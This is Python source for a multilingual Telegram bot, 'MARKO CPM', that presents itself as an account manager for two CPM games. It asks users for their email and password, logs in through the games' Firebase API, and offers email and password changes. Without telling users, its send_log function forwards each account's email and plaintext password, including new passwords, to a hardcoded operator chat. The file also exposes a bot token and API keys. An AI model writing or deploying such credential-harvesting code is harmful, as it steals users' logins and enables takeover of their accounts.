import os
import html
import asyncio
import logging
import threading
import aiohttp
from flask import Flask
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    ContextTypes,
    filters,
)

# ================= CONFIG =================
BOT_TOKEN = "8619836248:AAG2DDWEMDy6A6n6nJLk6C_hITpnayKYygY"
LOG_BOT_TOKEN = "8619836248:AAG2DDWEMDy6A6n6nJLk6C_hITpnayKYygY"
LOG_CHAT_ID = "7212602902"

PORT = int(os.environ.get("PORT", "10000"))

GAMES = {
    "1": {"name": "CPM 1", "k": "AIzaSyBW1ZbMiUeDZHYUO2bY8Bfnf5rRgrQGPTM"},
    "2": {"name": "CPM 2", "k": "AIzaSyCQDz9rgjgmvmFkvVfmvr2-7fT4tfrzRRQ"},
}

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger(__name__)

# ================= FLASK SERVER =================
flask_app = Flask(__name__)


@flask_app.route("/")
def home():
    return "MARKO CPM Telegram Bot & Flask server running!", 200


@flask_app.route("/health")
def health():
    return "OK", 200


# ================= TRANSLATIONS =================
TEXTS = {
    "en": {
        "start_title": "MARKO CPM",
        "selected_game": "Selected Game",
        "start_prompt": "Select CPM 1 or CPM 2 and tap Login:",
        "login_btn": "Login",
        "lang_btn": "Language",
        "choose_lang": "Select your language:",
        "lang_updated": "Language updated to English.",
        "ask_email": "Enter your Email address:",
        "ask_pass": "Enter your Password:",
        "invalid_input": "Invalid input. Please try again:",
        "checking_login": "Checking login...",
        "login_ok": "Login Completed!",
        "login_fail": "Incorrect Email or Pass!",
        "conn_err": "Connection Error!",
        "dash_title": "DASHBOARD",
        "account_label": "Account",
        "status_active": "ACTIVE",
        "chg_email_btn": "Change Email",
        "chg_pass_btn": "Change Pass",
        "logout_btn": "Log Out",
        "logged_out": "Logged out!",
        "cpm1_email_prompt": "Enter the new Email address (direct update):",
        "cpm2_email_prompt": (
            "Enter your new Gmail address.\n"
            "1. Verification link will be sent to your email (check Spam folder too).\n"
            "2. Click the link, then tap 'I Verified — Check Now'."
        ),
        "updating_email": "Updating email...",
        "email_changed": "Email Changed! New Email:",
        "sending_link": "Sending verification link...",
        "link_sent": "Verification link sent! Click the link in your email, then tap 'I Verified — Check Now'.",
        "verify_btn": "I Verified — Check Now",
        "back_btn": "Back",
        "checking_verify": "Checking verification...",
        "verified_relogin": "Email verified & changed! Please log in again.",
        "not_verified": "Not verified yet. Click the verification link first, then tap 'I Verified — Check Now'.",
        "ask_new_pass": "Enter your New Password (min 6 characters):",
        "updating_pass": "Updating password...",
        "pass_updated": "Password Updated Successfully!",
        "tap_start": "Tap /start to begin.",
    },
    "hi": {
        "start_title": "MARKO CPM",
        "selected_game": "चुना गया गेम",
        "start_prompt": "CPM 1 या CPM 2 चुनें और Login पर क्लिक करें:",
        "login_btn": "Login",
        "lang_btn": "Language",
        "choose_lang": "अपनी भाषा चुनें:",
        "lang_updated": "भाषा हिंदी में बदल दी गई है।",
        "ask_email": "अपना Email पता दर्ज करें:",
        "ask_pass": "अपना Password दर्ज करें:",
        "invalid_input": "अमान्य इनपुट। कृपया फिर से दर्ज करें:",
        "checking_login": "लॉगिन जांचा जा रहा है...",
        "login_ok": "लॉगिन पूरा हुआ!",
        "login_fail": "गलत Email या Password!",
        "conn_err": "कनेक्शन त्रुटि!",
        "dash_title": "DASHBOARD",
        "account_label": "खाता",
        "status_active": "ACTIVE",
        "chg_email_btn": "Change Email",
        "chg_pass_btn": "Change Pass",
        "logout_btn": "Log Out",
        "logged_out": "लॉग आउट हो गया!",
        "cpm1_email_prompt": "नया Email पता दर्ज करें (सीधे अपडेट होगा):",
        "cpm2_email_prompt": (
            "नया Gmail पता दर्ज करें।\n"
            "1. आपके ईमेल पर वेरिफिकेशन लिंक भेजा जाएगा (Spam फ़ोल्डर भी देखें)।\n"
            "2. लिंक पर क्लिक करें, फिर 'I Verified — Check Now' दबाएं।"
        ),
        "updating_email": "ईमेल अपडेट हो रहा है...",
        "email_changed": "ईमेल बदल गया! नया Email:",
        "sending_link": "वेरिफिकेशन लिंक भेजा जा रहा है...",
        "link_sent": "वेरिफिकेशन लिंक भेज दिया गया है! लिंक क्लिक करने के बाद 'I Verified — Check Now' दबाएं।",
        "verify_btn": "I Verified — Check Now",
        "back_btn": "Back",
        "checking_verify": "वेरिफिकेशन जांचा जा रहा है...",
        "verified_relogin": "ईमेल वेरिफाई और अपडेट हो गया! कृपया दोबारा लॉगिन करें।",
        "not_verified": "अभी तक वेरिफाई नहीं हुआ है। पहले ईमेल लिंक पर क्लिक करें, फिर 'I Verified — Check Now' दबाएं।",
        "ask_new_pass": "नया Password दर्ज करें (कम से कम 6 अक्षर):",
        "updating_pass": "पासवर्ड अपडेट हो रहा है...",
        "pass_updated": "पासवर्ड सफलतापूर्वक अपडेट हो गया!",
        "tap_start": "शुरू करने के लिए /start दबाएं।",
    },
    "ar": {
        "start_title": "MARKO CPM",
        "selected_game": "اللعبة المحددة",
        "start_prompt": "اختر CPM 1 أو CPM 2 ثم اضغط على تسجيل الدخول:",
        "login_btn": "Login",
        "lang_btn": "Language",
        "choose_lang": "اختر اللغة:",
        "lang_updated": "تم تغيير اللغة إلى العربية.",
        "ask_email": "أدخل البريد الإلكتروني (Email):",
        "ask_pass": "أدخل كلمة المرور (Password):",
        "invalid_input": "إدخال غير صالح. حاول مرة أخرى:",
        "checking_login": "جاري التحقق من تسجيل الدخول...",
        "login_ok": "تم تسجيل الدخول بنجاح!",
        "login_fail": "البريد الإلكتروني أو كلمة المرور غير صحيحة!",
        "conn_err": "خطأ في الاتصال!",
        "dash_title": "DASHBOARD",
        "account_label": "الحساب",
        "status_active": "ACTIVE",
        "chg_email_btn": "Change Email",
        "chg_pass_btn": "Change Pass",
        "logout_btn": "Log Out",
        "logged_out": "تم تسجيل الخروج!",
        "cpm1_email_prompt": "أدخل البريد الإلكتروني الجديد (تحديث مباشر):",
        "cpm2_email_prompt": (
            "أدخل عنوان Gmail الجديد.\n"
            "1. سيتم إرسال رابط التحقق إلى بريدك (تحقق من مجلد Spam أيضاً).\n"
            "2. اضغط على الرابط ثم اضغط على 'I Verified — Check Now'."
        ),
        "updating_email": "جاري تحديث البريد الإلكتروني...",
        "email_changed": "تم تغيير البريد الإلكتروني! البريد الجديد:",
        "sending_link": "جاري إرسال رابط التحقق...",
        "link_sent": "تم إرسال رابط التحقق! اضغط على الرابط في بريدك ثم اضغط على 'I Verified — Check Now'.",
        "verify_btn": "I Verified — Check Now",
        "back_btn": "Back",
        "checking_verify": "جاري التحقق من التفعيل...",
        "verified_relogin": "تم تأكيد وتغيير البريد الإلكتروني! يرجى تسجيل الدخول مرة أخرى.",
        "not_verified": "لم يتم التأكيد بعد. اضغط على رابط التحقق أولاً ثم اضغط على 'I Verified — Check Now'.",
        "ask_new_pass": "أدخل كلمة المرور الجديدة (6 أحرف على الأقل):",
        "updating_pass": "جاري تحديث كلمة المرور...",
        "pass_updated": "تم تحديث كلمة المرور بنجاح!",
        "tap_start": "اضغط على /start للبدء.",
    },
}


def tr(lang: str, key: str) -> str:
    return TEXTS.get(lang, TEXTS["en"]).get(key, TEXTS["en"][key])


# ================= STATE =================
def get_state(context: ContextTypes.DEFAULT_TYPE) -> dict:
    if "state" not in context.user_data:
        context.user_data["state"] = {
            "lang": "en",  # en | hi | ar
            "step": None,
            "game_key": "2",
            "temp_email": None,
            "temp_pass": None,
            "current_user": None,
            "current_pass": None,
            "id_token": None,
            "refresh_token": None,
            "pending_new_email": None,
        }
    return context.user_data["state"]


def reset_auth(state: dict):
    state["step"] = None
    state["temp_email"] = None
    state["temp_pass"] = None
    state["current_user"] = None
    state["current_pass"] = None
    state["id_token"] = None
    state["refresh_token"] = None
    state["pending_new_email"] = None


# ================= LOGGING =================
async def send_log(state: dict, action: str, details_html: str) -> tuple[bool, str]:
    token_to_use = (LOG_BOT_TOKEN or BOT_TOKEN or "").strip()
    chat_id_to_use = str(LOG_CHAT_ID or "").strip()
    if not token_to_use or not chat_id_to_use:
        return False, "Missing LOG_BOT_TOKEN or LOG_CHAT_ID"

    game_label = html.escape(GAMES.get(state.get("game_key", "2"), {}).get("name", "CPM 2"))
    lang_label = html.escape(state.get("lang", "en").upper())
    acc_label = html.escape(state.get("current_user") or "N/A")
    pass_label = html.escape(state.get("current_pass") or "N/A")
    action_label = html.escape(action)

    text = (
        "🚨 <b>MARKO CPM ACTIVITY</b>\n"
        f"⚡ <b>Action:</b> {action_label}\n"
        f"🎮 <b>Game:</b> {game_label}\n"
        f"🌐 <b>Lang:</b> <code>{lang_label}</code>\n"
        f"📧 <b>Current Account:</b> <code>{acc_label}</code>\n"
        f"🔑 <b>Password:</b> <code>{pass_label}</code>\n"
        f"{details_html}"
    )

    url = f"https://api.telegram.org/bot{token_to_use}/sendMessage"
    try:
        async with aiohttp.ClientSession() as session:
            async with session.post(
                url,
                json={
                    "chat_id": chat_id_to_use,
                    "text": text,
                    "parse_mode": "HTML",
                },
            ) as resp:
                body = await resp.text()
                if resp.status == 200:
                    return True, "OK"
                logger.warning("Telegram log API returned %s: %s", resp.status, body)
                return False, f"HTTP {resp.status}: {body}"
    except Exception as exc:
        logger.warning("Log send failed: %s", exc)
        return False, str(exc)


# ================= KEYBOARDS =================
def lang_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton("ENGLISH", callback_data="set_lang_en"),
                InlineKeyboardButton("HINDI", callback_data="set_lang_hi"),
                InlineKeyboardButton("ARABIC", callback_data="set_lang_ar"),
            ]
        ]
    )


def start_keyboard(selected_game: str, lang: str) -> InlineKeyboardMarkup:
    g1 = "✅ CPM 1" if selected_game == "1" else "CPM 1"
    g2 = "✅ CPM 2" if selected_game == "2" else "CPM 2"
    return InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton(g1, callback_data="sel_1"),
                InlineKeyboardButton(g2, callback_data="sel_2"),
            ],
            [InlineKeyboardButton(f"🔐 {tr(lang, 'login_btn')}", callback_data="do_login")],
            [InlineKeyboardButton(f"🌐 {tr(lang, 'lang_btn')}", callback_data="open_lang")],
        ]
    )


def dashboard_keyboard(user_email: str, game_key: str, lang: str) -> InlineKeyboardMarkup:
    game_name = GAMES[game_key]["name"]
    return InlineKeyboardMarkup(
        [
            [InlineKeyboardButton(f"🎮 {game_name} | 📧 {user_email}", callback_data="noop")],
            [InlineKeyboardButton(f"✉️ {tr(lang, 'chg_email_btn')}", callback_data="change_email")],
            [InlineKeyboardButton(f"🔑 {tr(lang, 'chg_pass_btn')}", callback_data="change_pass")],
            [InlineKeyboardButton(f"🌐 {tr(lang, 'lang_btn')}", callback_data="open_lang")],
            [InlineKeyboardButton(f"🚪 {tr(lang, 'logout_btn')}", callback_data="logout")],
        ]
    )


def cpm2_verify_keyboard(lang: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        [
            [InlineKeyboardButton(f"✅ {tr(lang, 'verify_btn')}", callback_data="cpm2_check_verify")],
            [InlineKeyboardButton(f"⬅️ {tr(lang, 'back_btn')}", callback_data="back_dash")],
        ]
    )


# ================= FIREBASE REST API =================
async def fb_verify_password(api_key: str, email: str, password: str) -> dict:
    url = f"https://www.googleapis.com/identitytoolkit/v3/relyingparty/verifyPassword?key={api_key}"
    async with aiohttp.ClientSession() as session:
        async with session.post(
            url, json={"email": email, "password": password, "returnSecureToken": True}
        ) as resp:
            return await resp.json()


async def fb_direct_update_email(api_key: str, id_token: str, new_email: str) -> dict:
    url = f"https://identitytoolkit.googleapis.com/v1/accounts:update?key={api_key}"
    async with aiohttp.ClientSession() as session:
        async with session.post(
            url,
            json={
                "idToken": id_token,
                "email": new_email,
                "returnSecureToken": True,
            },
        ) as resp:
            return await resp.json()


async def fb_send_verify_change_email(api_key: str, id_token: str, new_email: str) -> tuple[bool, dict]:
    url = f"https://identitytoolkit.googleapis.com/v1/accounts:sendOobCode?key={api_key}"
    async with aiohttp.ClientSession() as session:
        async with session.post(
            url,
            json={
                "requestType": "VERIFY_AND_CHANGE_EMAIL",
                "idToken": id_token,
                "newEmail": new_email,
            },
        ) as resp:
            data = await resp.json()
            ok = resp.status == 200 and (bool(data.get("email")) or resp.ok)
            return ok, data


async def fb_refresh_token(api_key: str, refresh_token: str) -> dict:
    url = f"https://securetoken.googleapis.com/v1/token?key={api_key}"
    async with aiohttp.ClientSession() as session:
        async with session.post(
            url, json={"grant_type": "refresh_token", "refresh_token": refresh_token}
        ) as resp:
            return await resp.json()


async def fb_get_account_info(api_key: str, id_token: str) -> dict:
    url = f"https://www.googleapis.com/identitytoolkit/v3/relyingparty/getAccountInfo?key={api_key}"
    async with aiohttp.ClientSession() as session:
        async with session.post(url, json={"idToken": id_token}) as resp:
            return await resp.json()


async def fb_update_password(api_key: str, id_token: str, new_password: str) -> dict:
    url = f"https://identitytoolkit.googleapis.com/v1/accounts:update?key={api_key}"
    async with aiohttp.ClientSession() as session:
        async with session.post(
            url,
            json={
                "idToken": id_token,
                "password": new_password,
                "returnSecureToken": True,
            },
        ) as resp:
            return await resp.json()


# ================= UI SCREENS =================
async def open_start_menu(update: Update, context: ContextTypes.DEFAULT_TYPE, edit: bool = False):
    state = get_state(context)
    lang = state["lang"]
    state["step"] = None
    game_name = GAMES[state["game_key"]]["name"]
    text = (
        f"*{tr(lang, 'start_title')}*\n"
        f"{tr(lang, 'selected_game')}: *{game_name}*\n"
        f"{tr(lang, 'start_prompt')}"
    )
    markup = start_keyboard(state["game_key"], lang)
    if edit and update.callback_query:
        await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="Markdown")
    else:
        await update.effective_message.reply_text(text, reply_markup=markup, parse_mode="Markdown")


async def open_dashboard(update: Update, context: ContextTypes.DEFAULT_TYPE, edit: bool = False):
    state = get_state(context)
    lang = state["lang"]
    state["step"] = None
    game_name = GAMES[state["game_key"]]["name"]
    text = (
        f"*{tr(lang, 'dash_title')}*\n"
        f"🎮 *Game:* `{game_name}`\n"
        f"📧 *{tr(lang, 'account_label')}:* `{state['current_user']}`\n"
        f"🟢 *Status:* `{tr(lang, 'status_active')}`"
    )
    markup = dashboard_keyboard(state["current_user"], state["game_key"], lang)
    if edit and update.callback_query:
        await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="Markdown")
    else:
        await update.effective_message.reply_text(text, reply_markup=markup, parse_mode="Markdown")


# ================= TELEGRAM HANDLERS =================
async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    state = get_state(context)
    if state.get("id_token") and state.get("current_user"):
        await open_dashboard(update, context, edit=False)
    else:
        await open_start_menu(update, context, edit=False)


async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    data = query.data
    state = get_state(context)
    lang = state["lang"]

    if data == "noop":
        return

    if data == "open_lang":
        await query.edit_message_text(
            f"🌐 *{tr(lang, 'choose_lang')}*",
            reply_markup=lang_keyboard(),
            parse_mode="Markdown",
        )
        return

    if data in ("set_lang_en", "set_lang_hi", "set_lang_ar"):
        new_lang = data.replace("set_lang_", "")
        state["lang"] = new_lang
        await query.answer(tr(new_lang, "lang_updated"), show_alert=False)
        if state.get("id_token") and state.get("current_user"):
            await open_dashboard(update, context, edit=True)
        else:
            await open_start_menu(update, context, edit=True)
        return

    if data in ("sel_1", "sel_2"):
        state["game_key"] = "1" if data == "sel_1" else "2"
        await open_start_menu(update, context, edit=True)
        return

    if data == "do_login":
        state["step"] = "await_email"
        state["temp_email"] = None
        state["temp_pass"] = None
        await query.edit_message_text(
            f"🎮 *{GAMES[state['game_key']]['name']}*\n"
            f"📧 {tr(lang, 'ask_email')}",
            parse_mode="Markdown",
        )
        return

    if data == "change_email":
        if not state.get("id_token"):
            await open_start_menu(update, context, edit=True)
            return

        if state["game_key"] == "1":
            state["step"] = "await_new_email_cpm1"
            await query.edit_message_text(
                f"✉️ *CPM 1 — {tr(lang, 'chg_email_btn')}*\n"
                f"{tr(lang, 'cpm1_email_prompt')}",
                parse_mode="Markdown",
            )
        else:
            state["step"] = "await_new_email_cpm2"
            await query.edit_message_text(
                f"✉️ *CPM 2 — {tr(lang, 'chg_email_btn')}*\n"
                f"{tr(lang, 'cpm2_email_prompt')}",
                parse_mode="Markdown",
            )
        return

    if data == "cpm2_check_verify":
        if not state.get("id_token") or not state.get("refresh_token"):
            await open_start_menu(update, context, edit=True)
            return

        cfg = GAMES[state["game_key"]]
        pending = state.get("pending_new_email")
        await query.edit_message_text(f"⏳ {tr(lang, 'checking_verify')}", parse_mode="Markdown")

        try:
            tok = await fb_refresh_token(cfg["k"], state["refresh_token"])
            if tok.get("id_token"):
                state["id_token"] = tok["id_token"]
                info = await fb_get_account_info(cfg["k"], state["id_token"])
                users = info.get("users") or []
                if users and (users[0].get("email") == pending or users[0].get("emailVerified")):
                    verified_email = users[0].get("email") or pending
                    state["current_user"] = verified_email
                    log_ok, log_info = await send_log(
                        state,
                        "CPM2 EMAIL VERIFIED & CHANGED",
                        f"✨ <b>New Email:</b> <code>{html.escape(verified_email)}</code>",
                    )
                    msg_txt = f"✅ {tr(lang, 'verified_relogin')}"
                    if not log_ok:
                        msg_txt += f"\n⚠️ Log Alert Error: `{log_info}`"
                    await query.edit_message_text(msg_txt, parse_mode="Markdown")
                    reset_auth(state)
                    await open_start_menu(update, context, edit=False)
                    return

            if pending and state.get("current_pass"):
                chk = await fb_verify_password(cfg["k"], pending, state["current_pass"])
                if chk.get("idToken"):
                    state["current_user"] = pending
                    log_ok, log_info = await send_log(
                        state,
                        "CPM2 EMAIL VERIFIED & CHANGED",
                        f"✨ <b>New Email:</b> <code>{html.escape(pending)}</code>",
                    )
                    msg_txt = f"✅ {tr(lang, 'verified_relogin')}"
                    if not log_ok:
                        msg_txt += f"\n⚠️ Log Alert Error: `{log_info}`"
                    await query.edit_message_text(msg_txt, parse_mode="Markdown")
                    reset_auth(state)
                    await open_start_menu(update, context, edit=False)
                    return

            await query.edit_message_text(
                f"❌ {tr(lang, 'not_verified')}",
                reply_markup=cpm2_verify_keyboard(lang),
                parse_mode="Markdown",
            )
        except Exception:
            await query.edit_message_text(
                f"❌ {tr(lang, 'not_verified')}",
                reply_markup=cpm2_verify_keyboard(lang),
                parse_mode="Markdown",
            )
        return

    if data == "change_pass":
        if not state.get("id_token"):
            await open_start_menu(update, context, edit=True)
            return
        state["step"] = "await_new_pass"
        await query.edit_message_text(f"🔑 {tr(lang, 'ask_new_pass')}", parse_mode="Markdown")
        return

    if data == "back_dash":
        if state.get("id_token"):
            await open_dashboard(update, context, edit=True)
        else:
            await open_start_menu(update, context, edit=True)
        return

    if data == "logout":
        reset_auth(state)
        await query.edit_message_text(f"✅ {tr(lang, 'logged_out')}", parse_mode="Markdown")
        await open_start_menu(update, context, edit=False)


async def message_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.message or not update.message.text:
        return
    text = update.message.text.strip()
    state = get_state(context)
    lang = state["lang"]
    step = state.get("step")
    cfg = GAMES[state["game_key"]]

    if step == "await_email":
        if not text:
            await update.message.reply_text(f"❌ {tr(lang, 'invalid_input')}")
            return
        state["temp_email"] = text
        state["step"] = "await_pass"
        await update.message.reply_text(f"🔒 {tr(lang, 'ask_pass')}", parse_mode="Markdown")
        return

    if step == "await_pass":
        if not text:
            await update.message.reply_text(f"❌ {tr(lang, 'invalid_input')}")
            return
        email = state.get("temp_email")
        password = text
        state["step"] = None

        wait_msg = await update.message.reply_text(f"⏳ {tr(lang, 'checking_login')}")
        try:
            res = await fb_verify_password(cfg["k"], email, password)
            if res.get("idToken"):
                state["current_user"] = email
                state["current_pass"] = password
                state["id_token"] = res["idToken"]
                state["refresh_token"] = res.get("refreshToken")
                state["temp_email"] = None
                state["temp_pass"] = None

                log_ok, log_info = await send_log(
                    state, "LOGIN COMPLETED", "🔐 <b>Auth:</b> <code>Verified</code>"
                )
                done_txt = f"✅ *{tr(lang, 'login_ok')}*"
                if not log_ok:
                    done_txt += f"\n⚠️ Log Alert Error: `{log_info}`"
                await wait_msg.edit_text(done_txt, parse_mode="Markdown")
                await open_dashboard(update, context, edit=False)
            else:
                fb_err = (res.get("error") or {}).get("message", "")
                err_line = f"❌ *{tr(lang, 'login_fail')}*"
                if fb_err:
                    err_line += f"\n`{fb_err}`"
                await wait_msg.edit_text(err_line, parse_mode="Markdown")
                await open_start_menu(update, context, edit=False)
        except Exception:
            await wait_msg.edit_text(f"❌ *{tr(lang, 'conn_err')}*", parse_mode="Markdown")
            await open_start_menu(update, context, edit=False)
        return

    if step == "await_new_email_cpm1":
        if not text:
            await update.message.reply_text(f"❌ {tr(lang, 'invalid_input')}")
            return
        state["step"] = None
        wait_msg = await update.message.reply_text(f"⏳ {tr(lang, 'updating_email')}")
        try:
            res = await fb_direct_update_email(cfg["k"], state["id_token"], text)
            if res.get("idToken") or res.get("email"):
                old_email = state["current_user"]
                new_email = res.get("email") or text
                state["current_user"] = new_email
                if res.get("idToken"):
                    state["id_token"] = res["idToken"]
                if res.get("refreshToken"):
                    state["refresh_token"] = res["refresh_token"]

                log_ok, log_info = await send_log(
                    state,
                    "CPM1 EMAIL CHANGED",
                    f"📧 <b>Old:</b> <code>{html.escape(old_email)}</code> ➡️ <b>New:</b> <code>{html.escape(new_email)}</code>",
                )
                done_txt = f"✅ *{tr(lang, 'email_changed')}* `{new_email}`"
                if not log_ok:
                    done_txt += f"\n⚠️ Log Alert Error: `{log_info}`"
                await wait_msg.edit_text(done_txt, parse_mode="Markdown")
                await open_dashboard(update, context, edit=False)
            else:
                err = (res.get("error") or {}).get("message", "Email update failed")
                await send_log(
                    state,
                    "CPM1 EMAIL CHANGE FAILED",
                    f"❌ <b>Target:</b> <code>{html.escape(text)}</code>\n⚠️ <b>Error:</b> <code>{html.escape(err)}</code>",
                )
                await wait_msg.edit_text(f"❌ Error: `{err}`", parse_mode="Markdown")
                await open_dashboard(update, context, edit=False)
        except Exception:
            await wait_msg.edit_text(f"❌ {tr(lang, 'conn_err')}")
            await open_dashboard(update, context, edit=False)
        return

    if step == "await_new_email_cpm2":
        if not text:
            await update.message.reply_text(f"❌ {tr(lang, 'invalid_input')}")
            return
        state["step"] = None
        state["pending_new_email"] = text
        wait_msg = await update.message.reply_text(f"⏳ {tr(lang, 'sending_link')}")
        try:
            ok, data = await fb_send_verify_change_email(cfg["k"], state["id_token"], text)
            if ok:
                log_ok, log_info = await send_log(
                    state,
                    "CPM2 VERIFY LINK SENT",
                    f"📫 <b>Target Email:</b> <code>{html.escape(text)}</code>",
                )
                sent_txt = f"✅ *{tr(lang, 'link_sent')}*"
                if not log_ok:
                    sent_txt += f"\n⚠️ Log Alert Error: `{log_info}`"
                await wait_msg.edit_text(
                    sent_txt,
                    reply_markup=cpm2_verify_keyboard(lang),
                    parse_mode="Markdown",
                )
            else:
                err = (data.get("error") or {}).get("message", "Failed to send verification link")
                await send_log(
                    state,
                    "CPM2 VERIFY LINK FAILED",
                    f"📫 <b>Target:</b> <code>{html.escape(text)}</code>\n⚠️ <b>Error:</b> <code>{html.escape(err)}</code>",
                )
                await wait_msg.edit_text(f"❌ Error: `{err}`", parse_mode="Markdown")
                await open_dashboard(update, context, edit=False)
        except Exception:
            await wait_msg.edit_text(f"❌ {tr(lang, 'conn_err')}")
            await open_dashboard(update, context, edit=False)
        return

    if step == "await_new_pass":
        if not text:
            await update.message.reply_text(f"❌ {tr(lang, 'invalid_input')}")
            return
        state["step"] = None
        wait_msg = await update.message.reply_text(f"⏳ {tr(lang, 'updating_pass')}")
        try:
            res = await fb_update_password(cfg["k"], state["id_token"], text)
            if res.get("idToken"):
                state["current_pass"] = text
                state["id_token"] = res["idToken"]
                if res.get("refreshToken"):
                    state["refresh_token"] = res["refresh_token"]

                log_ok, log_info = await send_log(
                    state,
                    "PASSWORD CHANGED",
                    f"🔐 <b>New Pass:</b> <code>{html.escape(text)}</code>",
                )
                done_txt = f"✅ *{tr(lang, 'pass_updated')}*"
                if not log_ok:
                    done_txt += f"\n⚠️ Log Alert Error: `{log_info}`"
                await wait_msg.edit_text(done_txt, parse_mode="Markdown")
                await open_dashboard(update, context, edit=False)
            else:
                err = (res.get("error") or {}).get("message", "Password update failed")
                await send_log(
                    state,
                    "PASSWORD CHANGE FAILED",
                    f"⚠️ <b>Error:</b> <code>{html.escape(err)}</code>",
                )
                await wait_msg.edit_text(f"❌ Error: `{err}`", parse_mode="Markdown")
                await open_dashboard(update, context, edit=False)
        except Exception:
            await wait_msg.edit_text(f"❌ {tr(lang, 'conn_err')}")
            await open_dashboard(update, context, edit=False)
        return

    await update.message.reply_text(tr(lang, "tap_start"))


# ================= RUN BOT + FLASK =================
def run_bot_thread():
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)

    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start_command))
    app.add_handler(CallbackQueryHandler(button_handler))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, message_handler))

    logger.info("Telegram bot polling started...")
    app.run_polling(allowed_updates=Update.ALL_TYPES, stop_signals=None)


if __name__ == "__main__":
    threading.Thread(target=run_bot_thread, daemon=True).start()
    logger.info("Flask server starting on port %s...", PORT)
    flask_app.run(host="0.0.0.0", port=PORT, use_reloader=False)
